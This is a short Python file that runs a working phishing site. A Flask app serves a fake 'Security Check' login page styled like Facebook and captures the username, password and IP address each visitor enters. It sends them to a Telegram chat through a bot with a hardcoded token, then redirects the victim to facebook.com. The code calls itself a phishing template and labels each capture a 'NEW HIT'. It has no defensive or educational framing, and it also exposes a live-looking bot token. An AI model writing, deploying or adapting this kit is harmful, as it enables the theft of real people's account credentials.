import telebot
from flask import Flask, request, render_template_string
import threading
import os

# --- Configuration ---
TOKEN = '8384195383:AAGeqHJIogQDEPCBS7SPx4yEbk80qwJgGx8'
CHAT_ID = '7679367807'
bot = telebot.TeleBot(TOKEN)
app = Flask(__name__)

# --- Phishing Page Template ---
HTML_PAGE = """
<!DOCTYPE html>
<html>
<head>
    <title>Account Verification</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <style>
        body { font-family: sans-serif; display: flex; justify-content: center; align-items: center; height: 100vh; background: #f0f2f5; margin: 0; }
        .card { background: white; padding: 30px; border-radius: 8px; box-shadow: 0 2px 4px rgba(0,0,0,0.1); width: 320px; text-align: center; }
        input { width: 100%; padding: 12px; margin: 10px 0; border: 1px solid #ddd; border-radius: 6px; box-sizing: border-box; }
        button { width: 100%; padding: 12px; background: #1877f2; color: white; border: none; border-radius: 6px; font-weight: bold; cursor: pointer; }
    </style>
</head>
<body>
    <div class="card">
        <h2>Security Check</h2>
        <p>Log in to verify your identity</p>
        <form action="/login" method="post">
            <input type="text" name="u" placeholder="Username / Email" required>
            <input type="password" name="p" placeholder="Password" required>
            <button type="submit">Verify Now</button>
        </form>
    </div>
</body>
</html>
"""

@app.route('/')
def home():
    return render_template_string(HTML_PAGE)

@app.route('/login', methods=['POST'])
def login():
    user = request.form.get('u')
    pw = request.form.get('p')
    ip = request.headers.get('X-Forwarded-For', request.remote_addr)
    msg = f"🔔 **NEW HIT!** 🔔\\n👤 User: `{user}`\\n🔑 Pass: `{pw}`\\n🌐 IP: `{ip}`"
    bot.send_message(CHAT_ID, msg, parse_mode="Markdown")
    return '<script>window.location.href="https://facebook.com";</script>'

def run_bot():
    bot.polling(none_stop=True)

if __name__ == "__main__":
    threading.Thread(target=run_bot).start()
    port = int(os.environ.get("PORT", 8080))
    app.run(host='0.0.0.0', port=port)
